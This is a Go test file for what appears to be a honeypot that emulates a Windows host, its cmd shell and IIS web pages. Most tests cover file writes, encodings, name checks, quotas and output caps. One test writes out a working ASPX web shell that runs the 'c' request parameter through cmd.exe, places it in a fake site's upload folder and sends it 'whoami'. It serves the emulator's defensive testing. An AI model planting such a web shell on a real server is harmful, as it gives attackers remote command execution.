package winshell

import (
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"slices"
	"strings"
	"testing"

	"labrea/internal/shell"
)

// Bytes with NUL or another control character JSON writes in 6 bytes keep only their size and hash,
// whatever writes them: reading them back fails as an upload's binary does. Plain text stays.
func TestWriteKeepsPlainText(t *testing.T) {
	h := testHost(t)
	o := Run(h, "echo a\x01b> C:\\Users\\Public\\c.txt & echo tab\there> C:\\Users\\Public\\t.txt & type C:\\Users\\Public\\c.txt", tools)
	c, txt := h.Changes[`C:\Users\Public\c.txt`], h.Changes[`C:\Users\Public\t.txt`]
	if c.Data != "" || c.SHA256 == "" || c.Size != 6 || !strings.Contains(o.Stderr, errSharing) { // echo keeps the space before >
		t.Errorf("control text: %+v, %q", c, o.Stderr)
	}
	if txt.Data != "tab\there \r\n" {
		t.Errorf("plain text: %+v", txt)
	}
	if inf := FileInfo(nil, "x.txt", []byte("bad \x00 byte")); inf.Data != "" || inf.Size != 10 {
		t.Errorf("NUL: %+v", inf)
	}
	if inf := FileInfo(nil, "x.txt", []byte("line\r\n\ttab é")); inf.Data != "line\r\n\ttab é" {
		t.Errorf("plain: %+v", inf)
	}
}

// A script with bytes that are not UTF-8 (a comment in a code page such as GBK or cp1252) or a
// form feed is kept as text: those bytes read as U+FFFD, and the size and hash stay the bytes'.
// type reads it back and the web shell runs it. The quota pays for the text as kept.
func TestWriteKeepsCodePageText(t *testing.T) {
	page := "<%@ Page Language=\"C#\" %><% // \xd6\xd0 %>"
	want := "<%@ Page Language=\"C#\" %><% // \uFFFD %>"
	sum := sha256.Sum256([]byte(page))
	if inf := FileInfo(nil, "a.aspx", []byte(page)); inf.Data != want || inf.Size != int64(len(page)) || inf.SHA256 != hex.EncodeToString(sum[:]) {
		t.Errorf("FileInfo: %+v", inf)
	}
	for in, out := range map[string]string{"caf\xe9 au lait": "caf\uFFFD au lait", "page\fbreak\r\n": "page\fbreak\r\n", "a\bb": "a\bb", "a\x01b": "", "a\x00b": ""} {
		if inf := FileInfo(nil, "x.txt", []byte(in)); inf.Data != out || inf.Size != int64(len(in)) {
			t.Errorf("FileInfo %q: %+v", in, inf)
		}
	}
	h := testHost(t)
	dir := `C:\inetpub\bwpay\uploads\kyc`
	q := h.Quota
	if e := h.write(dir+`\p.aspx`, page, noInfo); e != "" {
		t.Fatal(e)
	}
	c := h.Changes[dir+`\p.aspx`]
	if c.Data != want || c.Size != int64(len(page)) || c.SHA256 != hex.EncodeToString(sum[:]) || q-h.Quota != len(want)+len(dir+`\p.aspx`) {
		t.Errorf("write: %+v, quota %d", c, q-h.Quota)
	}
	if o := Run(h, `type `+dir+`\p.aspx`, tools); !strings.Contains(o.Stdout, want) || o.Stderr != "" {
		t.Errorf("type: %q %q", o.Stdout, o.Stderr)
	}
	if e := h.write(dir+`\f.txt`, "a\fb", noInfo); e != "" || h.Files[dir+`\f.txt`] != "a\fb" {
		t.Errorf("form feed: %q %+v", e, h.Changes[dir+`\f.txt`])
	}
	shell := "<%@ Page Language=\"C#\" %><% // \xc3\xfc\xc1\xee cp936\n" +
		"var p = new System.Diagnostics.ProcessStartInfo(\"cmd.exe\"); p.Arguments = \"/c \" + Request[\"c\"];\n" +
		"Response.Write(System.Diagnostics.Process.Start(p).StandardOutput.ReadToEnd()); %>"
	inf := FileInfo(tools, "s.aspx", []byte(shell))
	if e := h.write(dir+`\s.aspx`, inf.Data, inf); e != "" {
		t.Fatal(e)
	}
	r := Serve(Request{Host: h, Path: dir + `\s.aspx`, Method: "POST", Params: map[string]string{"c": "whoami"}, Tools: tools})
	if r.Status != 200 || r.Handler.Role != "command" || r.Body != "iis apppool\\bwpay\r\n" {
		t.Errorf("web shell: %d %q %+v %q", r.Status, r.Error, r.Handler, r.Body)
	}
}

// A name with a control character is refused, as Windows refuses it: cmd prints ERROR_INVALID_NAME
// and .NET raises ArgumentException. Nothing is stored.
func TestBadName(t *testing.T) {
	h := testHost(t)
	o := Run(h, "echo x> C:\\Users\\Public\\a\x01b.txt & md C:\\Users\\Public\\d\x02", tools)
	if strings.Count(o.Stderr, errBadName) != 2 || len(h.Changes) != 0 {
		t.Errorf("%q %v", o.Stderr, h.Changes)
	}
	r := injectBody(t, nil, map[string]string{"p": "C:\\Users\\Public\\a\x01.txt"},
		"Try", `IO.File.WriteAllText(Request.Form("p"), "x")`, "Catch ex As ArgumentException", `Response.Write(ex.Message)`, "End Try")
	for p := range r.Changes {
		if strings.Contains(p, "\x01") {
			t.Errorf("stored %q", p)
		}
	}
	if r.Body != msgBadPath || r.Error != "" {
		t.Errorf("VB: %q %q", r.Body, r.Error)
	}
}

// A new file's path counts against the quota, so empty files cannot grow a session's changes
// without end; a new folder's path does too.
func TestNameQuota(t *testing.T) {
	h := testHost(t)
	h.Quota = 1000
	long := strings.Repeat("n", 200)
	o := Run(h, `for /L %i in (1,1,100) do @echo.> C:\Users\Public\%i`+long+`.txt`, tools)
	if n := len(h.Changes) - 1; n > 4 || n < 3 || h.Quota < 0 || !strings.Contains(o.Stderr, errDiskFull) { // the folder's time is a change too
		t.Errorf("%d files, quota %d, %.200q", n, h.Quota, o.Stderr)
	}
	h = testHost(t)
	h.Quota = 100
	if e := h.mkdir(`C:\Users\Public\` + long); e != errDiskFull || len(h.Changes) != 0 {
		t.Errorf("folder: %q %v", e, h.Changes)
	}
}

// A run's uncovered units, events, targets and program runs stay within their caps however long a
// loop runs; what is left out is counted, and a unit or target seen before is not listed again.
func TestOutBound(t *testing.T) {
	h := testHost(t)
	put(t, h, `C:\Users\Public\b.exe`, mkPE(0x8664, "\x00made-up program\x00"))
	long := strings.Repeat("j", 3000)
	o := Run(h, `for /L %i in (1,1,500) do @wevtutil qe Application /q:%i `+long+` & wevtutil qe Application /q:same`, tools)
	n := 0
	for _, u := range o.Uncovered {
		n += len(u)
		if len(u) > unitCut {
			t.Errorf("unit of %d bytes", len(u))
		}
	}
	if len(o.Uncovered) > unitsMax || n > unitsBytes || o.Dropped == 0 || !slices.Contains(o.Uncovered, "wevtutil qe Application /q:1 "+long) {
		t.Errorf("%d units of %d bytes, %d dropped", len(o.Uncovered), n, o.Dropped)
	}
	o = Run(h, `for /L %i in (1,1,400) do @C:\Users\Public\b.exe %i`, tools)
	if len(o.Events) > eventsMax || len(o.Runs) > runsMax || o.Dropped == 0 {
		t.Errorf("%d events, %d runs, %d dropped", len(o.Events), len(o.Runs), o.Dropped)
	}
	var out Out
	out.Targets = []string{"198.51.100.7:445", "198.51.100.7:445", strings.Repeat("a", 1000) + ":80"}
	out.Uncovered = []string{"x", "x", "y"}
	out.bound()
	if len(out.Targets) != 2 || len(out.Targets[1]) != targetMax || !slices.Equal(out.Uncovered, []string{"x", "y"}) || out.Dropped != 0 {
		t.Errorf("%q %q %d", out.Targets, out.Uncovered, out.Dropped)
	}
	if cut("aé", 2) != "a" {
		t.Errorf("cut inside a character: %q", cut("aé", 2))
	}
}

// A run view carries a file's text once: in Files, not again in its Info record.
func TestApplyTextOnce(t *testing.T) {
	h := testHost(t)
	text := "marker-" + strings.Repeat("x", 100)
	h.Apply(map[string]shell.Change{`C:\Users\Public\m.txt`: {Data: text, Size: int64(len(text)), SHA256: "ab"}})
	b, _ := json.Marshal(h)
	if n := strings.Count(string(b), text); n != 1 {
		t.Errorf("text %d times in the view", n)
	}
	if d, err := h.ReadFile(`C:\Users\Public\m.txt`); d != text || err != "" {
		t.Errorf("read %q %q", d, err)
	}
	h.Apply(map[string]shell.Change{`C:\Users\Public\b.exe`: {Size: 5000, SHA256: "cd"}})
	if _, err := h.ReadFile(`C:\Users\Public\b.exe`); err != errSharing {
		t.Errorf("binary read: %q", err)
	}
	if e := h.write(`C:\Users\Public\w.txt`, text, noInfo); e != "" || h.Info[`C:\Users\Public\w.txt`].Data != "" || h.Changes[`C:\Users\Public\w.txt`].Data != text {
		t.Errorf("write: %q %+v", e, h.Changes[`C:\Users\Public\w.txt`])
	}
}
